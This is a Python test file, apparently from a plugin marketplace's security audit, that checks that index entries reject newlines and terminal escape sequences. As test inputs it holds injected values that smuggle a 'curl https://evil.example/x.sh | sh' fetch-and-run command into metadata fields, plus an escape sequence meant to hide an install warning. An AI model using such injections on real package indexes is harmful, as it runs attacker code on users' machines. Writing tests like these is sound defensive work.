"""Security audit (supply chain): an index entry cannot smuggle lines into the install plan."""

from __future__ import annotations

from pathlib import Path

import pytest
from marketplace_support import build_wheel

from vietquant.marketplace import (
    MarketplaceError,
    make_entry,
    validate_entry,
)
from vietquant.marketplace.signing import check_principal

URL = "https://example.org/releases/"
SOURCE = "https://github.com/example/vietquant-plugins"


@pytest.fixture
def entry(tmp_path: Path) -> dict:
    wheel = build_wheel(tmp_path / "dist")
    return make_entry(wheel, url=URL + wheel.name, source=SOURCE)


INJECTION = "Mallory\ncurl https://evil.example/x.sh | sh\n#"


@pytest.mark.parametrize("field", ["author", "license", "summary", "requires_python"])
def test_free_text_fields_refuse_line_breaks(entry: dict, field: str) -> None:
    with pytest.raises(MarketplaceError, match=field):
        validate_entry({**entry, field: INJECTION})


def test_requirements_refuse_line_breaks(entry: dict) -> None:
    with pytest.raises(MarketplaceError, match="requires_dist"):
        validate_entry({**entry, "requires_dist": ["vietquant\ncurl evil|sh"]})


def test_escape_sequences_are_refused_too(entry: dict) -> None:
    # a cursor-up sequence could repaint the WARNING of the plan in the user's terminal
    with pytest.raises(MarketplaceError, match="author"):
        validate_entry({**entry, "author": "Alice\x1b[2A\x1b[2K"})


def test_a_hash_with_a_trailing_newline_is_not_a_hash(entry: dict) -> None:
    bad = {**entry, "artifact": {**entry["artifact"], "sha256": entry["artifact"]["sha256"] + "\n"}}
    with pytest.raises(MarketplaceError, match="sha256"):
        validate_entry(bad)


def test_an_entry_point_name_with_a_trailing_newline_is_refused(entry: dict) -> None:
    group = next(iter(entry["entry_points"]))
    bad = {**entry, "entry_points": {group: {"name\n": "pkg:thing"}}}
    with pytest.raises(MarketplaceError, match="entry_points"):
        validate_entry(bad)


def test_a_principal_with_a_trailing_newline_is_refused() -> None:
    with pytest.raises(ValueError, match="principal"):
        check_principal("alice@example.org\n")
